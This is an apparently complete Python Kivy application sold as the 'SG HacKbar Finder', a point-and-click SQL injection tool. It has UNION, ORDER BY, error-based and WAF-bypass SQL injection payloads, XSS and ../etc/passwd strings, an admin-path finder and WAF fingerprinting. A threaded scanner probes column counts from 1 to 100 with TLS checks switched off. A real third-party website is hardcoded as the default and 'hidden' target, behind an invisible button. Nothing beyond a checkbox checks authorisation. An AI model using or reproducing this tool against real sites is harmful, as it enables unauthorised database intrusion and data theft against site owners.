#!/usr/bin/env python3
"""
X2.0 / SG HacKbar Finder — Sigma Team X2.0
Dev: Md Somrat Hossian
Includes: Fast 1..100 scanner + Hackbar + Piske Pe hidden-link button.
"""

import concurrent.futures
import os
import re
import ssl
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

from kivy.app import App
from kivy.clock import Clock
from kivy.metrics import dp
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.checkbox import CheckBox
from kivy.uix.gridlayout import GridLayout
from kivy.uix.label import Label
from kivy.uix.progressbar import ProgressBar
from kivy.uix.scrollview import ScrollView
from kivy.uix.spinner import Spinner
from kivy.uix.textinput import TextInput
from kivy.uix.image import Image
from kivy.core.window import Window

BG = (0.015, 0.025, 0.035, 1)
PANEL = (0.04, 0.075, 0.11, 1)
GREEN = (0.1, 0.85, 0.55, 1)
CYAN = (0.15, 0.78, 0.95, 1)
ORANGE = (0.95, 0.55, 0.15, 1)
RED = (0.85, 0.2, 0.25, 1)
TEXT = (0.86, 0.9, 0.94, 1)
MUTED = (0.45, 0.55, 0.62, 1)

Window.clearcolor = BG

TITLE = "X2.0 / SG HacKbar"
DEV = "Md Somrat Hossian"

# --- Hidden link inside the invisible-text image ---
# আপনি এখানে যেকোনো লিংক/পেলোড বদলাতে পারেন
HIDDEN_TARGET = "https://www.tagoreweb.in/index.php?id=1"

DEFAULT_STEPS = [
    ("simple",     "https://example.com/index.php?id=1+ORDER+BY+{}--+-"),
    ("simple",     "https://example.com/index.php?id=1+GROUP+BY+{}--+-"),
    ("cumulative", "https://example.com/index.php?id=1+ORDER+BY+"),
    ("cumulative", "https://example.com/index.php?id=1+GROUP+BY+"),
]

UNION = {
    "None": "",
    "UNION SELECT 1,2,3": "UNION+SELECT+1,2,{}--+-",
    "4X METHOD": "UNION+SELECT+NULL,NULL,NULL,NULL+FROM+dual--+-",
    "UNION SELECT null,null,null": "UNION+SELECT+{}--+-",
    "UNION SELECT '1','2','3'": "UNION+SELECT+'{}','2','3'--+-",
    "UNION(SELECT(1))": "UNION(SELECT({}))--+-",
    "UNION SELECT BOF": "UNION+SELECT+BOF+{}--+-",
    "JOIN METHOD": "JOIN+{}--+-",
    "UNION SELECT 0X (HAXOR)": "UNION+SELECT+0X{}--+-",
    "UNION SELECT ~1,~2,~3": "UNION+SELECT+{}--+-",
}

PAYLOADS = {
    "Column Count": "' ORDER BY {n}--+",
    "Union Statements": "' UNION SELECT 1,2,3--+",
    "Basic Statements": "' OR '1'='1--+",
    "DIOS": "' AND 1=1--+",
    "Local Variable": "' AND @a:=1--+",
    "Error": "' AND extractvalue(1,concat(0x7e,version()))--+",
    "WAF Bypass": "'/*!50000OR*/ 1=1--+",
    "MSSQL": "'; WAITFOR DELAY '0:0:2'--",
    "XSS": "<script>alert(1)</script>",
    "LFI": "../../../../etc/passwd",
    "Admin Finder": "/admin",
}

WAF_SIGS = [
    ("Cloudflare", r"cloudflare|cf-ray|__cfduid|cf-chl"),
    ("Sucuri", r"sucuri|x-sucuri-id"),
    ("AWS WAF", r"awswaf|aws-waf|x-amzn-errortype"),
    ("Akamai", r"akamaighost|akamai|x-akamai"),
    ("Imperva", r"incap_ses|visid_incap|x-iinfo|imperva"),
    ("F5 BIG-IP", r"bigip|f5-asm"),
    ("ModSecurity", r"mod_security|modsecurity|owasp.*crs"),
    ("FortiWeb", r"fortiweb|fortigate"),
    ("Wordfence", r"wordfence|wfvt_"),
    ("Generic WAF", r"access denied|request blocked|firewall|waf"),
]


def fetch(url: str, timeout: float = 5.0):
    try:
        ctx = ssl._create_unverified_context()
        req = urllib.request.Request(
            url, headers={"User-Agent": "X2.0-HacKbar-Finder/1.1"}
        )
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
            body = resp.read().decode("utf-8", errors="replace")
            hdrs = {k.lower(): v for k, v in resp.headers.items()}
            return resp.status, body, hdrs
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", errors="replace") if exc.fp else ""
        hdrs = {k.lower(): v for k, v in exc.headers.items()} if exc.headers else {}
        return exc.code, body, hdrs
    except Exception:
        return 0, "", {}


def has_number(html: str) -> bool:
    text = re.sub(r"<script.*?</script>", " ", html, flags=re.S | re.I)
    text = re.sub(r"<style.*?</style>", " ", text, flags=re.S | re.I)
    text = re.sub(r"<[^>]+>", " ", text)
    return bool(re.search(r"\d", text))


def detect_waf(hdrs: dict, body: str, code: int) -> str:
    blob = " ".join(f"{k}:{v}" for k, v in hdrs.items()).lower() + " " + body[:2000].lower()
    for name, pat in WAF_SIGS:
        if re.search(pat, blob):
            return name
    if code in (403, 406, 429):
        return "Generic WAF / Rate-Limit"
    return ""


def strip_tags(html: str) -> str:
    t = re.sub(r"<script.*?</script>", " ", html, flags=re.S | re.I)
    t = re.sub(r"<style.*?</style>", " ", t, flags=re.S | re.I)
    t = re.sub(r"<[^>]+>", " ", t)
    return re.sub(r"\s+", " ", t).strip()


def btn_style(b, color=PANEL, fg=TEXT, fs=dp(9.5), h=dp(28)):
    b.background_normal = ""
    b.background_color = color
    b.color = fg
    b.bold = True
    b.font_size = fs
    b.size_hint_y = None
    b.height = h
    return b


class HiddenImageButton(Button):
    """Invisible-text image-like button. Tap opens hidden link."""
    def __init__(self, target_url: str, **kw):
        super().__init__(**kw)
        self.target_url = target_url
        self.background_normal = ""
        self.background_color = (0.04, 0.08, 0.12, 1)  # dark tile, no visible text
        self.text = ""  # no text shown
        self.opacity = 0.95


class Root(BoxLayout):
    def __init__(self, **kw):
        super().__init__(orientation="vertical", padding=dp(4), spacing=dp(4), **kw)
        self.logs = []
        self.running = False
        self.max_n = 100
        self.delay = 0.12
        self.workers = 6
        self.waf_hits = 0
        self.waf_name = ""

        self._build_header()
        self._build_url_and_controls()
        self._build_hackbar_grid()
        self._build_piske_pe()
        self._build_scanner_panel()
        self._build_output_panel()

    def _build_header(self):
        hdr = BoxLayout(size_hint_y=None, height=dp(24), padding=(dp(6), 0))
        hdr.add_widget(Label(
            text="● SG HACKBAR · X2.0", color=GREEN, bold=True,
            font_size=dp(11), halign="left", valign="middle", size_hint_x=0.6))
        hdr.add_widget(Label(
            text="BY TEAM SIGMA X2.0", color=CYAN, font_size=dp(9),
            halign="right", valign="middle", size_hint_x=0.4))
        self.add_widget(hdr)

    def _build_url_and_controls(self):
        self.url_input = TextInput(
            text=HIDDEN_TARGET,
            multiline=True, size_hint_y=None, height=dp(52),
            background_color=PANEL, foreground_color=TEXT,
            cursor_color=GREEN, font_size=dp(12))
        self.add_widget(self.url_input)

        r1 = BoxLayout(size_hint_y=None, height=dp(28), spacing=dp(3))
        for label, col, fn in [
            ("<", PANEL, self.on_back),
            (">", PANEL, self.on_forward),
            ("Clear", (0.3, 0.05, 0.08, 1), self.on_clear),
            ("Execute", (0.04, 0.3, 0.18, 1), self.on_execute),
            ("Reload", PANEL, self.on_reload),
            ("Stop", PANEL, self.on_stop),
            ("Copy", PANEL, self.on_copy),
            ("Paste", PANEL, self.on_paste),
        ]:
            b = btn_style(Button(text=label), color=col)
            b.bind(on_press=lambda _b, f=fn: f())
            r1.add_widget(b)
        self.add_widget(r1)

        r2 = BoxLayout(size_hint_y=None, height=dp(28), spacing=dp(4))
        self.mode = Spinner(
            text="auto", values=("auto", "simple", "cumulative"),
            size_hint_x=0.35, background_color=CYAN, color=(0.05, 0.05, 0.05, 1),
            bold=True, font_size=dp(10))
        self.union_spinner = Spinner(
            text="Union (optional)", values=list(UNION.keys()),
            size_hint_x=0.40, background_color=ORANGE,
            color=(0.05, 0.05, 0.05, 1), bold=True, font_size=dp(10))
        self.consent_cb = CheckBox(
            active=False, size_hint=(None, 1), width=dp(28), color=GREEN)
        r2.add_widget(self.mode)
        r2.add_widget(self.union_spinner)
        r2.add_widget(self.consent_cb)
        r2.add_widget(Label(
            text="X2.0 ✓", color=GREEN, bold=True, font_size=dp(10),
            size_hint_x=0.25))
        self.add_widget(r2)

        r3 = BoxLayout(size_hint_y=None, height=dp(30), spacing=dp(4))
        self.run_btn = btn_style(
            Button(text="▶ RUN 1..100 SCAN"), color=GREEN,
            fg=(0.02, 0.05, 0.03, 1), h=dp(30))
        self.run_btn.bind(on_press=self.start_scan)
        self.stop_btn = btn_style(
            Button(text="■ STOP", disabled=True), color=RED,
            fg=(0.05, 0.02, 0.02, 1), h=dp(30))
        self.stop_btn.bind(on_press=self.stop_scan)
        r3.add_widget(self.run_btn)
        r3.add_widget(self.stop_btn)
        self.add_widget(r3)

    def _build_hackbar_grid(self):
        grid = GridLayout(cols=4, size_hint_y=None, height=dp(56), spacing=dp(3))
        for label in [
            "Column Count", "Union Statements", "Basic Statements", "DIOS",
            "Local Variable", "Error", "WAF Bypass", "Admin Finder",
        ]:
            b = btn_style(Button(text=label), color=PANEL, h=dp(26), fs=dp(9))
            b.bind(on_press=lambda _b, l=label: self.inject_payload(l))
            grid.add_widget(b)
        self.add_widget(grid)

    def _build_piske_pe(self):
        row = BoxLayout(size_hint_y=None, height=dp(44), spacing=dp(6))
        # Invisible-text image tile: looks like a dark picture, opens HIDDEN_TARGET on tap
        self.piske_pe = HiddenImageButton(
            target_url=HIDDEN_TARGET,
            size_hint=(0.72, 1))
        self.piske_pe.bind(on_press=self.on_piske_pe)

        # Optional visual frame/label without revealing the link
        self.piske_pe_label = Label(
            text="", color=TEXT, font_size=dp(8), size_hint_x=0.28)

        row.add_widget(self.piske_pe)
        row.add_widget(self.piske_pe_label)
        self.add_widget(row)

    def _build_scanner_panel(self):
        self.progress = ProgressBar(max=100, value=0, size_hint_y=None, height=dp(10))
        self.add_widget(self.progress)
        self.status = Label(
            text="● Ready — WAF-aware 1..100 scan", color=MUTED,
            font_size=dp(10), size_hint_y=None, height=dp(18))
        self.add_widget(self.status)

    def _build_output_panel(self):
        self.scroll = ScrollView(size_hint=(1, 1))
        self.out = Label(
            text="Console ready.\nUse Hackbar buttons, RUN 1..100 SCAN, or tap the hidden image tile.",
            halign="left", valign="top", markup=True,
            size_hint_y=None, color=TEXT, font_size=dp(10.5))
        self.out.bind(texture_size=self._resize)
        self.scroll.add_widget(self.out)
        self.add_widget(self.scroll)

        self.add_widget(Label(
            text=f"Dev : {DEV}", font_size=dp(9), color=MUTED,
            size_hint_y=None, height=dp(16)))

    def _resize(self, *_):
        self.out.height = max(self.out.texture_size[1], dp(100))
        self.out.width = max(self.scroll.width - dp(8), dp(100))
        self.out.text_size = (self.out.width, None)

    def log(self, msg: str):
        def _do(dt):
            self.logs.append(msg)
            self.out.text = "\n".join(self.logs[-600:])
            self._resize()
        Clock.schedule_once(_do, 0)

    def set_status(self, text: str, color=MUTED):
        Clock.schedule_once(lambda dt: (
            setattr(self.status, "text", text),
            setattr(self.status, "color", color)), 0)

    def current_url(self) -> str:
        return self.url_input.text.strip().splitlines()[0].strip()

    # ---------- Piske Pe hidden-link behavior ----------
    def on_piske_pe(self, *_):
        if not self.consent_cb.active:
            self.log("[color=ffaa00]⚠ Tick [X2.0 ✓] before opening hidden link.[/color]")
            self.set_status("Consent [X2.0 ✓] required", ORANGE)
            return
        self.log("[color=15bfee]🖼 Piske Pe tapped — following hidden target.[/color]")
        self.url_input.text = self.piske_pe.target_url
        self.set_status("Opening hidden target...", CYAN)
        threading.Thread(
            target=self._load_hidden, args=(self.piske_pe.target_url,), daemon=True
        ).start()

    def _load_hidden(self, url: str):
        code, body, hdrs = fetch(url)
        waf = detect_waf(hdrs, body, code)
        snippet = strip_tags(body)[:3000] or body[:3000]
        self.log(f"[color=22d353]HTTP {code} | WAF: {waf or 'None'} | {url}[/color]\n{snippet[:1200]}")
        Clock.schedule_once(
            lambda dt: setattr(self.status, "text", f"● Hidden target HTTP {code}"),
            0)

    # ---------- Hackbar actions ----------
    def on_back(self, *_):
        self.set_status("Back requested", MUTED)

    def on_forward(self, *_):
        self.set_status("Forward requested", MUTED)

    def on_clear(self, *_):
        self.url_input.text = "https://example.com"
        self.out.text = ""
        self.logs = []
        self.set_status("Cleared", MUTED)

    def on_copy(self, *_):
        self.set_status("URL ready to copy", CYAN)

    def on_paste(self, *_):
        self.set_status("Paste from keyboard", MUTED)

    def on_reload(self, *_):
        self.on_execute()

    def on_stop(self, *_):
        self.running = False
        self.set_status("Stopped", RED)
        self.log("[color=ff4444]■ Stopped[/color]")

    def on_execute(self, *_):
        url = self.current_url()
        if not url.startswith(("http://", "https://")):
            self.set_status("Invalid URL — need http:// or https://", RED)
            return
        self.log(f"[color=15bfee]GET {url}[/color]")
        threading.Thread(target=self._load_single, args=(url,), daemon=True).start()

    def _load_single(self, url: str):
        code, body, hdrs = fetch(url)
        waf = detect_waf(hdrs, body, code)
        snippet = strip_tags(body)[:4000] or body[:4000]
        info = f"HTTP {code} | WAF: {waf or 'None'} | {len(body)} bytes"
        self.log(f"[color=22d353]{info}[/color]\n{snippet[:1500]}")
        self.set_status(f"HTTP {code} · {waf or 'OK'}", GREEN if code == 200 else ORANGE)

    def inject_payload(self, name: str):
        payload = PAYLOADS.get(name, "")
        url = self.current_url()
        if not url:
            self.set_status("URL required", RED)
            return
        if payload:
            n = 5 if name == "Column Count" else 1
            p = payload.format(n=n) if "{n}" in payload else payload
            new_url = url + ("&" if "?" in url else "?") + urllib.parse.quote(p)
            self.url_input.text = new_url
            self.log(f"[color=ffaa00]Injected {name}: {p}[/color]")
            self._load_single(new_url)
        else:
            self.on_execute()

    # ---------- Fast Scanner ----------
    def _probe_one(self, idx: int, u: str):
        if not self.running:
            return None
        code, body, hdrs = fetch(u)
        waf = detect_waf(hdrs, body, code)
        if waf and code in (403, 406, 429):
            self.waf_hits += 1
            self.log(f"[color=ffaa00]► {idx}: [{code}] 🛡 WAF Block ({waf})[/color]")
            time.sleep(min(1.0, 0.25 * self.waf_hits))
        elif code == 200 and has_number(body):
            self.log(f"[color=22d353]► {idx}: [200] ✅ HIT  {u}[/color]")
            return (idx, True, code)
        elif code >= 500:
            self.log(f"[color=ffaa00]► {idx}: [{code}] ⚠ Server Error[/color]")
        else:
            self.log(f"► {idx}: [{code}] {'🛡 '+waf if waf else ''}  {u}")
        Clock.schedule_once(lambda dt, n=idx, c=code: self._update_progress(n, c), 0)
        time.sleep(self.delay)
        return (idx, False, code)

    def _update_progress(self, n: int, code: int):
        self.progress.value = n
        waf_note = f" | WAF blocks: {self.waf_hits}" if self.waf_hits else ""
        self.set_status(f"● Probe {n}/{self.max_n} | HTTP {code}{waf_note}", CYAN)

    def _run_batch(self, urls):
        with concurrent.futures.ThreadPoolExecutor(max_workers=self.workers) as ex:
            futures = [ex.submit(self._probe_one, i, u) for i, u in urls]
            for fut in concurrent.futures.as_completed(futures):
                res = fut.result()
                if res and res[1]:
                    self.log(f"[color=22d353]★★ HIT FOUND at probe {res[0]} ★★[/color]")
                    self.running = False
                    for f in futures:
                        f.cancel()
                    return True
        return False

    def stop_scan(self, *_):
        self.running = False
        self.log("[color=ff4444]■ Stopped by user.[/color]")
        self.set_status("● Stopped", RED)

    def start_scan(self, *_):
        if not self.consent_cb.active:
            self.log("[color=ffaa00]⚠ Tick [X2.0 ✓] to confirm authorization.[/color]")
            self.set_status("Consent [X2.0 ✓] required", ORANGE)
            return
        raw_url = self.current_url()
        mode = self.mode.text
        tmpl = UNION.get(self.union_spinner.text, "")

        if mode != "auto":
            if not raw_url:
                self.log("[color=ff4444]✖ URL required.[/color]")
                return
            if mode == "simple" and "{}" not in raw_url and "{}" not in tmpl:
                self.log("[color=ff4444]✖ Simple mode needs {} in URL.[/color]")
                return

        if tmpl and raw_url:
            raw_url = raw_url.rstrip("/") + "+" + tmpl

        self.running = True
        self.logs = []
        self.out.text = ""
        self.progress.value = 0
        self.waf_hits = 0
        self.run_btn.disabled = True
        self.stop_btn.disabled = False
        self.set_status("● Scanning 1..100 ...", CYAN)

        if mode == "auto":
            threading.Thread(target=self.worker_auto, daemon=True).start()
        else:
            threading.Thread(
                target=self.worker_single, args=(mode, raw_url), daemon=True
            ).start()

    def worker_single(self, mode: str, url: str):
        self.log(f"[color=15bfee]=== Fast {mode} scan (1..{self.max_n}) ===[/color]")
        urls = []
        for i in range(1, self.max_n + 1):
            if mode == "simple":
                urls.append((i, url.format(i)))
            else:
                nums = ",".join(str(n) for n in range(1, i + 1))
                urls.append((i, url + nums))
        hit = self._run_batch(urls)
        self._finish(hit)

    def worker_auto(self):
        steps = list(DEFAULT_STEPS)
        base = self.current_url()
        tmpl = UNION.get(self.union_spinner.text, "")
        if base:
            if tmpl:
                base = base + "+" + tmpl
            steps = [
                ("simple", f"{base}+ORDER+BY+{{}}--+-"),
                ("simple", f"{base}+GROUP+BY+{{}}--+-"),
                ("cumulative", f"{base}+ORDER+BY+"),
                ("cumulative", f"{base}+GROUP+BY+"),
            ]
        for idx, (mode, pattern) in enumerate(steps, 1):
            if not self.running:
                break
            self.log(f"\n[color=15bfee]=== Step {idx}/4 ({mode}) 1..{self.max_n} ===[/color]")
            urls = []
            for i in range(1, self.max_n + 1):
                if mode == "simple":
                    urls.append((i, pattern.format(i)))
                else:
                    nums = ",".join(str(n) for n in range(1, i + 1))
                    urls.append((i, pattern + nums))
            if self._run_batch(urls):
                break
        self._finish(False)

    def _finish(self, hit: bool):
        Clock.schedule_once(lambda dt: self._do_finish(hit), 0)

    def _do_finish(self, hit: bool):
        self.running = False
        self.run_btn.disabled = False
        self.stop_btn.disabled = True
        waf_note = f" | WAF blocks: {self.waf_hits} ({self.waf_name})" if self.waf_hits else ""
        if hit:
            self.set_status(f"● Completed — HIT found ✅{waf_note}", GREEN)
        else:
            self.set_status(f"● Completed — no HIT{waf_note}", MUTED)


class HackbarFinderApp(App):
    def build(self):
        self.title = TITLE
        return Root()


if __name__ == "__main__":
    HackbarFinderApp().run()